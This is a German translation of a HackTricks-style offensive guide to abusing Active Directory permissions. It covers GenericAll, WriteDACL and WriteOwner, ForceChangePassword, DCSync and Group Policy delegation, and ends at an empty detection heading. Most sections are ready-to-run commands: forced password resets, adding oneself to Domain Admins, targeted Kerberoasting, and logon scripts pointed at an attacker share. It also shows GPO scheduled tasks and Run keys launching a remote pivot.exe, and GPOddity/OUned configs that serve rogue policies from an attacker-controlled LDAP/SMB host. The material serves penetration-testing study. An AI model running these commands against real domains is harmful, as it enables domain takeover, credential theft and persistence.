# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Missbrauch von Active-Directory-ACLs/ACEs

{{#include ../../../banners/hacktricks-training.md}}

**Diese Seite fasst größtenteils die Techniken aus** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **und** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Weitere Informationen finden Sie in den Originalartikeln.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Informationen zum Missbrauch von ACLs für gelöschte Objekte und zur Reaktivierung von Konten finden Sie unter [Reaktivierung im AD-Papierkorb](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**GenericAll-Berechtigungen für Benutzer**

Diese Berechtigung gewährt einem Angreifer die vollständige Kontrolle über ein Zielbenutzerkonto. Sobald die `GenericAll`-Berechtigungen mit dem Befehl `Get-ObjectAcl` bestätigt wurden, kann ein Angreifer:

- **Das Passwort des Ziels ändern**: Mit `net user <username> <password> /domain` kann der Angreifer das Passwort des Benutzers zurücksetzen.
- Unter Linux können Sie dasselbe über SAMR mit Samba `net rpc` tun:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Wenn das Konto deaktiviert ist, UAC-Flag entfernen**: Mit `GenericAll` kann `userAccountControl` bearbeitet werden. Unter Linux kann BloodyAD das Flag `ACCOUNTDISABLE` entfernen:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Gezieltes Kerberoasting**: Weisen Sie dem Benutzerkonto einen SPN zu, damit es für Kerberoasting anfällig wird. Verwenden Sie anschließend Rubeus und targetedKerberoast.py, um die Hashes der Ticket-Granting-Tickets (TGT) zu extrahieren und zu knacken.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **Gezieltes ASREPRoasting**: Deaktivieren Sie die Vorauthentifizierung für den Benutzer, damit dessen Konto für ASREPRoasting anfällig wird.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Shadow Credentials / Key Credential Link**: Mit `GenericAll`-Berechtigungen für einen Benutzer können Sie ein zertifikatsbasiertes Anmeldeinformationselement hinzufügen und sich als dieser Benutzer authentifizieren, ohne sein Passwort zu ändern. Siehe:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**GenericAll-Berechtigungen für Gruppen**

Diese Berechtigung ermöglicht es einem Angreifer, die Gruppenmitgliedschaften zu ändern, wenn er über `GenericAll`-Berechtigungen für eine Gruppe wie `Domain Admins` verfügt. Nachdem der Angreifer den Distinguished Name der Gruppe mit `Get-NetGroup` ermittelt hat, kann er:

- **Sich selbst zur Gruppe „Domain Admins“ hinzufügen**: Dies ist direkt über Befehle oder mithilfe von Modulen wie Active Directory oder PowerSploit möglich.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Unter Linux können Sie auch mit BloodyAD sich selbst zu beliebigen Gruppen hinzufügen, wenn Sie über GenericAll-/Write-Mitgliedschaftsberechtigungen für diese Gruppen verfügen. Ist die Zielgruppe in „Remote Management Users“ verschachtelt, erhalten Sie sofort WinRM-Zugriff auf Hosts, die diese Gruppe berücksichtigen:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write für Computer/Benutzer**

Diese Berechtigungen für ein Computerobjekt oder ein Benutzerkonto ermöglichen Folgendes:

- **Ressourcenbasierte eingeschränkte Kerberos-Delegierung**: Ermöglicht die Übernahme eines Computerobjekts.
- **Shadow Credentials**: Mit dieser Technik können Sie ein Computer- oder Benutzerkonto imitieren, indem Sie die Berechtigungen zum Erstellen von Shadow Credentials ausnutzen.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Ein Objekt in eine OU mit geerbten Berechtigungen verschieben

Ein Angriffspfad kann **Verschiebeberechtigungen für ein Konto** mit **von einer Ziel-OU geerbten Schreibberechtigungen** kombinieren, selbst wenn keine der beiden Identitäten die sensiblen Attribute des Kontos zunächst ändern kann. Überprüfen Sie die Verschiebungsberechtigungen des Quellobjekts und `CreateChild` für das Ziel, verschieben Sie das Objekt und überprüfen Sie anschließend erneut die effektive DACL. Zum Beispiel verschiebt `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` von powerview.py den Benutzer; eine kontrollierte Gruppe mit geerbtem `GenericWrite` für diese OU kann anschließend ein [Schattenanmeldedaten](shadow-credentials.md)-Objekt hinzufügen. Durch die Verschiebung wird das geerbte Recht nicht automatisch erstellt.<sup>[[18]](#references)</sup>

Wenn Sie `GenericAll` für eine OU haben, aber keine geeignete geerbte ACE, kann `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` eine für deren untergeordnete Objekte hinzufügen. Testen Sie das Zielkonto separat: **Bei durch AdminSDHolder geschützten Konten ist die Vererbung deaktiviert**, daher kann eine OU-ACE normale Benutzer betreffen, bei einem geschützten Benutzer jedoch wirkungslos sein. Siehe [AdminSDHolder und SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Ein separater Missbrauchsweg besteht, wenn ein privilegiertes Skript zur geplanten Bereinigung OUs anhand von ACEs auswählt, die von einem Angreifer beeinflusst werden können, und dann `Set-ADObject -Clear adminCount` **sowie** `$acl.SetAccessRuleProtection($False, $False)` für deren untergeordnete Objekte ausführt. Wenn Sie die DACL der OU ändern können, weisen Sie der vom Skript geprüften Gruppe die erforderliche ACE mit `ExtendedRight` oder `GenericAll` zu; überprüfen Sie außerdem separat, ob Sie die Aufgabe auslösen können. Die privilegierte Aufgabe kann dann die Vererbung für ein zuvor geschütztes Konto wiederherstellen, sodass die OU-ACE angewendet wird. Prüfen Sie das genaue Skript, die Berechtigung zum Auslösen und die resultierende DACL; das alleinige Löschen von `adminCount` aktiviert die Vererbung nicht wieder, und SDProp kann Konten erneut schützen, die weiterhin Mitglied geschützter Gruppen sind.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty für Gruppe**

Wenn ein Benutzer für eine bestimmte Gruppe (z. B. `Domain Admins`) über `WriteProperty`-Berechtigungen für alle Objekte verfügt, kann er:

- **Sich selbst zur Gruppe „Domain Admins“ hinzufügen**: Dies ist durch die Kombination der Befehle `net user` und `Add-NetGroupUser` möglich und ermöglicht eine Rechteausweitung innerhalb der Domäne.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (Selbstmitgliedschaft) für Gruppe**

Dieses Recht ermöglicht es Angreifern, sich selbst bestimmten Gruppen wie `Domain Admins` hinzuzufügen, indem sie Befehle verwenden, die die Gruppenmitgliedschaft direkt ändern. Mit der folgenden Befehlsfolge können sie sich selbst hinzufügen:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (Selbstmitgliedschaft)**

Ein ähnliches Recht, mit dem Angreifer sich direkt zu Gruppen hinzufügen können, indem sie Gruppeneigenschaften ändern, sofern sie für diese Gruppen das Recht `WriteProperty` besitzen. Die Überprüfung und Ausübung dieses Rechts erfolgt mit:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Das `ExtendedRight` für einen Benutzer in Bezug auf `User-Force-Change-Password` ermöglicht das Zurücksetzen von Passwörtern, ohne das aktuelle Passwort zu kennen. Dieses Recht lässt sich mit PowerShell oder alternativen Befehlszeilentools überprüfen und ausnutzen. Dabei stehen mehrere Möglichkeiten zum Zurücksetzen des Passworts eines Benutzers zur Verfügung, darunter interaktive Sitzungen und Einzeiler für nicht interaktive Umgebungen. Die Befehle reichen von einfachen PowerShell-Aufrufen bis zur Verwendung von `rpcclient` unter Linux und veranschaulichen die Vielseitigkeit der Angriffsvektoren.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner für Gruppe**

Wenn ein Angreifer feststellt, dass er über `WriteOwner`-Berechtigungen für eine Gruppe verfügt, kann er den Besitzer der Gruppe auf sich selbst ändern. Dies ist besonders folgenreich, wenn es sich bei der Gruppe um `Domain Admins` handelt, denn durch die Änderung des Besitzers erhält man weitergehende Kontrolle über Gruppenattribute und Mitgliedschaften. Der Vorgang umfasst das Ermitteln des richtigen Objekts mit `Get-ObjectAcl` und anschließend die Verwendung von `Set-DomainObjectOwner`, um den Besitzer entweder anhand der SID oder des Namens zu ändern.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite für Benutzer**

Diese Berechtigung ermöglicht es einem Angreifer, Benutzereigenschaften zu ändern. Mit `GenericWrite`-Zugriff kann der Angreifer insbesondere den Pfad des Anmeldeskripts eines Benutzers ändern, um bei dessen Anmeldung ein schädliches Skript auszuführen. Dazu wird der Befehl `Set-ADObject` verwendet, um die Eigenschaft `scriptpath` des Zielbenutzers so zu aktualisieren, dass sie auf das Skript des Angreifers verweist.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Ein enger gefasster `WriteProperty`-ACE, der auf das Attribut [`scriptPath` des Benutzers](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e) beschränkt ist, kann ausreichen; `GenericWrite` ist nicht erforderlich. Kombinieren Sie dieses Attributrecht mit einem beschreibbaren Skript im `SYSVOL\<domain>\scripts`- oder `NETLOGON`-Verzeichnisbaum der Domäne und prüfen Sie anschließend, ob sich der Zielbenutzer wahrscheinlich anmeldet und das Skript erreicht. Das Skript wird bei der Anmeldung im Kontext dieses Benutzers ausgeführt. Prüfen Sie die effektiven AD- und Datei-/Freigabe-ACLs getrennt; ein passender Allow-ACE oder ein beschreibbares Verzeichnis allein weist nicht den vollständigen Angriffsweg nach.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite für Gruppen**

Mit dieser Berechtigung können Angreifer Gruppenmitgliedschaften manipulieren, etwa indem sie sich selbst oder andere Benutzer zu bestimmten Gruppen hinzufügen. Dazu wird ein Anmeldeinformationsobjekt erstellt und verwendet, um Benutzer zu einer Gruppe hinzuzufügen oder daraus zu entfernen; anschließend werden die Änderungen der Mitgliedschaft mit PowerShell-Befehlen überprüft.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Unter Linux kann Samba `net` Mitglieder hinzufügen oder entfernen, wenn Sie über `GenericWrite` für die Gruppe verfügen (nützlich, wenn PowerShell/RSAT nicht verfügbar ist):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Der Besitz eines AD-Objekts sowie `WriteDACL`-Berechtigungen dafür ermöglichen es einem Angreifer, sich selbst `GenericAll`-Berechtigungen für das Objekt zu erteilen. Dies wird durch Manipulation über ADSI erreicht und ermöglicht die vollständige Kontrolle über das Objekt sowie die Änderung seiner Gruppenmitgliedschaften. Dennoch gibt es Einschränkungen beim Ausnutzen dieser Berechtigungen mit den Cmdlets `Set-Acl` / `Get-Acl` des Active-Directory-Moduls.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Schnelle Übernahme mit WriteDACL/WriteOwner (PowerView)

Wenn Sie `WriteOwner` und `WriteDacl` für ein Benutzer- oder Dienstkonto besitzen, können Sie mit PowerView die vollständige Kontrolle übernehmen und das Kennwort zurücksetzen, ohne das alte Kennwort zu kennen:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Möglicherweise müssen Sie zunächst den Besitzer auf sich selbst ändern, wenn Sie nur über `WriteOwner` verfügen:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Überprüfen Sie den Zugriff nach dem Zurücksetzen des Kennworts mit einem beliebigen Protokoll (SMB/LDAP/RDP/WinRM).

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replikation in der Domäne (DCSync)**

Der DCSync-Angriff nutzt bestimmte Replikationsberechtigungen in der Domäne, um einen Domänencontroller nachzuahmen und Daten, einschließlich Benutzeranmeldedaten, zu synchronisieren. Diese leistungsstarke Technik erfordert Berechtigungen wie `DS-Replication-Get-Changes`, wodurch Angreifer vertrauliche Informationen aus der AD-Umgebung extrahieren können, ohne direkten Zugriff auf einen Domänencontroller zu haben.<sup>[[5]](#references)</sup> [**Hier erfahren Sie mehr über den DCSync-Angriff.**](../dcsync.md)

## GPO-Delegierung <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Delegierung von Gruppenrichtlinienobjekten (GPOs)

Delegierter Zugriff zur Verwaltung von Gruppenrichtlinienobjekten (GPOs) kann erhebliche Sicherheitsrisiken bergen. Wenn beispielsweise einem Benutzer wie `offense\spotless` Rechte zur Verwaltung von GPOs delegiert werden, kann er über Berechtigungen wie **WriteProperty**, **WriteDacl** und **WriteOwner** verfügen. Diese Berechtigungen können für böswillige Zwecke missbraucht werden, wie mithilfe von PowerView ermittelt werden kann: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>GPO-Berechtigungen ermitteln

Um falsch konfigurierte GPOs zu identifizieren, lassen sich die Cmdlets von PowerSploit miteinander verketten. So können GPOs gefunden werden, die ein bestimmter Benutzer verwalten darf: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Computer, auf die eine bestimmte Richtlinie angewendet wird**: Es lässt sich ermitteln, auf welche Computer eine bestimmte GPO angewendet wird, um den möglichen Auswirkungsbereich besser zu verstehen. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Auf einem bestimmten Computer angewendete Richtlinien**: Mit Befehlen wie `Get-DomainGPO` lässt sich ermitteln, welche Richtlinien auf einen bestimmten Computer angewendet werden.

**OUs, auf die eine bestimmte Richtlinie angewendet wird**: Die von einer bestimmten Richtlinie betroffenen Organisationseinheiten (OUs) lassen sich mit `Get-DomainOU` ermitteln.

Mit dem Tool [**GPOHound**](https://github.com/cogiceo/GPOHound) können Sie ebenfalls GPOs auflisten und darin enthaltene Probleme finden.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>GPO missbrauchen – New-GPOImmediateTask

Falsch konfigurierte GPOs können ausgenutzt werden, um Code auszuführen, beispielsweise durch das Erstellen einer sofort ausgeführten geplanten Aufgabe. Damit lässt sich ein Benutzer zur Gruppe der lokalen Administratoren auf den betroffenen Computern hinzufügen, wodurch seine Berechtigungen erheblich ausgeweitet werden:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>GroupPolicy-Modul – GPO missbrauchen

Mit dem GroupPolicy-Modul können, sofern es installiert ist, neue GPOs erstellt und verknüpft sowie Einstellungen wie Registrierungswerte festgelegt werden, um auf betroffenen Computern Hintertüren auszuführen. Für diese Methode muss die GPO aktualisiert werden, und ein Benutzer muss sich am Computer anmelden, damit die Ausführung erfolgt:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse – GPO missbrauchen

SharpGPOAbuse ermöglicht den Missbrauch vorhandener GPOs, indem Aufgaben hinzugefügt oder Einstellungen geändert werden, ohne dass neue GPOs erstellt werden müssen. Für dieses Tool müssen vorhandene GPOs geändert oder mithilfe von RSAT-Tools neue GPOs erstellt werden, bevor Änderungen angewendet werden:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Richtlinienaktualisierung erzwingen

GPOs werden üblicherweise etwa alle 90 Minuten aktualisiert. Um diesen Vorgang zu beschleunigen, insbesondere nach einer Änderung, kann auf dem Zielcomputer der Befehl `gpupdate /force` ausgeführt werden, um sofort eine Richtlinienaktualisierung zu erzwingen. Mit diesem Befehl werden Änderungen an GPOs angewendet, ohne dass der nächste automatische Aktualisierungszyklus abgewartet werden muss.

### <span class="translation-source-anchor" id="under-the-hood"></span>Ein Blick unter die Haube

Bei der Überprüfung der geplanten Aufgaben einer bestimmten GPO, etwa der `Misconfigured Policy`, lässt sich das Hinzufügen von Aufgaben wie `evilTask` bestätigen. Diese Aufgaben werden mithilfe von Skripten oder Befehlszeilentools erstellt, die das Systemverhalten ändern oder Berechtigungen erweitern sollen.

Die Struktur der Aufgabe, wie sie in der von `New-GPOImmediateTask` erzeugten XML-Konfigurationsdatei dargestellt ist, beschreibt die Einzelheiten der geplanten Aufgabe – einschließlich des auszuführenden Befehls und seiner Auslöser. Diese Datei veranschaulicht, wie geplante Aufgaben innerhalb von GPOs definiert und verwaltet werden, und bietet eine Möglichkeit, beliebige Befehle oder Skripte im Rahmen der Richtliniendurchsetzung auszuführen.

### <span class="translation-source-anchor" id="users-and-groups"></span>Benutzer und Gruppen

GPOs ermöglichen auch die Manipulation von Benutzer- und Gruppenmitgliedschaften auf Zielsystemen. Durch direkte Bearbeitung der Richtliniendateien für Benutzer und Gruppen können Angreifer Benutzer privilegierten Gruppen hinzufügen, etwa der lokalen Gruppe `administrators`. Dies ist durch die Delegation von Berechtigungen zur Verwaltung von GPOs möglich, die das Ändern von Richtliniendateien erlaubt, um neue Benutzer aufzunehmen oder Gruppenmitgliedschaften zu ändern.

Die XML-Konfigurationsdatei für Benutzer und Gruppen legt fest, wie diese Änderungen umgesetzt werden. Durch das Hinzufügen von Einträgen zu dieser Datei lassen sich bestimmten Benutzern auf betroffenen Systemen erhöhte Berechtigungen gewähren. Diese Methode ermöglicht eine direkte Rechteausweitung durch die Manipulation von GPOs.

Prüfen Sie bei Sicherheitseinstellungen wie der Mitgliedschaft in lokalen Gruppen und Benutzerrechten auch die angewendete GPO-Vorlage unter `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` sowie die ACL des Verzeichnisses `SecEdit`. Ein beschreibbares Verzeichnis oder eine beschreibbare Datei ist ein Ansatzpunkt für die Prüfung: Ob eine Änderung wirksam werden kann, hängt weiterhin vom effektiven Zugriff auf die SYSVOL-Freigabe, von Verweigerungs- und geerbten ACLs, den Berechtigungen des Gruppenrichtliniencontainers, dem Geltungsbereich der Richtlinie und der Aktualisierung auf dem Client ab. Die Mitgliedschaft in einer Gruppe namens „GPO Managers“ allein begründet keine Bearbeitungsrechte. [Microsoft dokumentiert diesen Vorlagenpfad sowie die Trennung zwischen Gruppenrichtliniencontainer und -vorlage.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Darüber hinaus kommen weitere Methoden zur Codeausführung oder zur Aufrechterhaltung von Persistenz infrage, etwa die Nutzung von Anmelde- und Abmeldeskripten, die Änderung von Registrierungsschlüsseln für den automatischen Start, die Installation von Software über .msi-Dateien oder die Bearbeitung von Dienstkonfigurationen. Diese Techniken bieten verschiedene Möglichkeiten, durch den Missbrauch von GPOs den Zugriff aufrechtzuerhalten und Zielsysteme zu kontrollieren.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Umleitung des GPC-/GPT-Abrufs zu authentifizierten Rogue-Diensten

Eine GPO besteht aus einem LDAP-**Gruppenrichtliniencontainer (GPC)** mit Metadaten und einer über SMB gehosteten **Gruppenrichtlinienvorlage (GPT)** mit den Richtliniendateien. Bei der Aktualisierung folgt der Client dem `gPLink` des Containers, liest den referenzierten GPC und dessen `gPCFileSysPath` und lädt anschließend die GPT von diesem UNC-Pfad herunter. Daher kann Schreibzugriff entweder auf den GPC selbst oder auf den `gPLink` einer OU, eines Standorts oder einer Domäne in eine privilegierte Richtlinienverarbeitung umgewandelt werden.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Vergiftung von `gPCFileSysPath` mit GPOddity

Kann der kontrollierte Prinzipal auf den Ziel-GPC schreiben (direkt oder über **NTLM-Relay an LDAP**), ersetzt er `gPCFileSysPath` durch einen UNC-Pfad, der auf einem vom Angreifer gehosteten Server liegt. [GPOddity](https://github.com/synacktiv/GPOddity) automatisiert die LDAP-Änderung und stellt eine schädliche GPT bereit, die richtlinienbasierte Moduldateien oder eine Sofortaufgabe enthält, die der Gruppenrichtlinienclient als `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Eine anonyme oder nicht an Zugangsdaten gebundene SMB-Freigabe reicht bei aktuellen Windows-Clients nicht aus: SMB Secure Negotiate erfordert den Nachweis einer erfolgreichen Authentifizierung. Der Rogue-Dienst muss daher die Domänenidentität überprüfen, den SMB-Sitzungsschlüssel ableiten und seine Antworten korrekt signieren. Konfigurieren Sie GPOddity im eingebetteten Modus mit einem kontrollierten Computerkonto und dessen Dienstschlüssel und wählen Sie dann im Abschnitt `[COMMANDS]` eine Nutzlast für Computer- oder Benutzerseite aus.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Sonderfall Benutzer-GPO:** Auch nach MS16-072 erstellt Windows weiterhin zwei SMB2-Sitzungen innerhalb derselben **TCP-Verbindung**: Die Benutzersitzung liest `GPT.INI`, anschließend liest die Sitzung des Computerkontos die wirksame Konfiguration, beispielsweise `ScheduledTasks.xml`. Ein Rogue-Server muss den Authentifizierungsstatus, die Sitzungsschlüssel und die Signaturschlüssel daher nach SMB2-`SessionId` und nicht nur nach Socket indizieren. Der in GPOddity/OUned eingebettete Scapy-Fork implementiert dies mithilfe von `SMBStreamSocketMultiplexing` und einem multiplexingfähigen `SMBServer`; Server mit Impacket/Scapy für nur eine Sitzung verwenden andernfalls den falschen Signaturstatus erneut und scheitern bei Benutzerrichtlinien.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Vergiftung von `gPLink` mit OUned

Mit `WriteGPLink`, `GenericWrite` oder einer gleichwertigen Kontrolle über eine OU, einen Standort oder eine Domäne kann ein Angreifer einen Link hinzufügen, dessen GPC-DN von einem LDAP-Host bereitgestellt wird, den der Angreifer kontrolliert. Diese Technik wurde ursprünglich von Petros Koutroumpis vorgestellt; [OUned](https://github.com/synacktiv/OUned) automatisiert den LDAP-Schreibzugriff und die Kette aus schädlichem GPC und GPT.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Das Opfer authentifiziert sich zunächst beim manipulierten LDAP-Dienst und erhält ein GPC, dessen `gPCFileSysPath` auf den manipulierten SMB-Dienst verweist; anschließend authentifiziert es sich bei SMB und wendet das bereitgestellte GPT an. OUned benötigt daher ein Konto mit einem LDAP-SPN, ein Computerkonto mit einem HOST-SPN für SMB (dasselbe Computerkonto kann beides erfüllen) sowie eine DNS-Auflösung oder Weiterleitung, die die Ports 389 und 445 an den Host des Operators leitet.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Der eingebettete Scapy-LDAP-Server von OUned validiert Kerberos/SPNEGO mithilfe des echten Schlüssels des kontrollierten Dienstes und stellt beliebige GPC-Daten aus JSON bereit. Der leere JSON-Schlüssel bildet rootDSE ab, Präfixe `base64:` kennzeichnen Binärwerte, und der Server unterstützt add/delete/modify/search sowie Suchen vom Typ `BASE`, `LEVEL` und `SUBTREE`; er kann ohne Schutz sowie mit Integritätsschutz oder Vertraulichkeit aushandeln. Dadurch lässt sich der Dienst wiederverwenden, wenn eine andere Windows-Komponente einem vom Angreifer kontrollierten LDAP-Verweis folgt, aber auf authentifiziertem LDAP besteht.<sup>[[15]](#references)</sup>

Gehen Sie nicht davon aus, dass die Synchronisierung eines Kontokennworts mit einer Dummy-Domäne alle Kerberos-Schlüssel reproduziert: RC4 wird aus dem Kennwort abgeleitet, während AES bei der String-zu-Schlüssel-Ableitung auch ein Salt verwendet, das sich aus dem Hostnamen bzw. der Domäne des Principals ableitet. Wenn Sie den tatsächlichen AES-Schlüssel des Kontos an `KerberosSSP` übergeben, müssen Sie RC4 nicht durch eine erkennbare Änderung an `msDS-SupportedEncryptionTypes` erzwingen, das das Computerkonto selbst ändern kann.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Erkennungshinweise

